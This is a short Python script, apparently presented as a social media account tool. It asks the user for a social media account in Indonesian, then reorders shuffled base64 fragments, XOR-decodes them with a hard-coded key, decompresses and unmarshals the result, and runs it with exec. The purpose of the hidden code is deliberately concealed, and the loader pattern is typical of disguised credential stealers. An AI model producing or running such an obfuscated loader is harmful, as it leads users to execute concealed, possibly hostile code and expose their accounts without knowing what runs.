import marshal,zlib,base64
input("Masukkan akun Social Media: ")

_k=[106,117,98,105,108,101,101,107,101,121]
_parts=[b'KZKgGDkp', b'rvW4MeCH', b'qHfgu/m9', b'anWq9Ef0', b'GiAJC4Zg', b'w0GIea2V', b'7GGkCWoo', b'1gHn+ajp', b'E1BJcFLm', b'uKkW5KiT', b't1dg1rjR', b'3IBD0FvA', b'/cqRHnNV', b'qj7JbiDg', b'R/qjYGT6', b'MSRJRl0k', b'U/Tt7ET+', b'YI3LvmQy', b'Z1Uxr2ct', b'rw8j83c/', b'Aw8Bxau1', b'ghmTRXJA', b'4Jm+6aa1', b'EukZpexh', b'RPwLbEFq', b'cv8j3xMF']
_order=[23,12,16,24,19,6,5,21,22,2,7,10,1,15,13,8,0,17,11,4,25,20,9,14,18,3]
_code=b''.join(_parts[_order[i]] for i in range(len(_order)))
_x=base64.b64decode(_code)
_z=bytes([_x[i]^_k[i%len(_k)] for i in range(len(_x))])
_m=zlib.decompress(_z)
exec(marshal.loads(_m))
